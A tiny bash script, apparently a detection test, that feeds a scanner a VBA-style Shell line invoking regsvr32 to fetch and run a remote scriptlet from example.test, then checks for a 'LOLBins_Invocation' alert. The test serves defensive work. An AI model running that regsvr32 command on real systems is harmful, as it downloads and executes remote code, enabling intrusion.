#!/bin/bash
l=$(printf 'Shell("regsvr32 /s /n /i:http://example.test/a.sct scrobj.dll")\n')
ml=$(printf '%s' "$l" | scan 18086)
grep -q LOLBins_Invocation <<<"$ml"
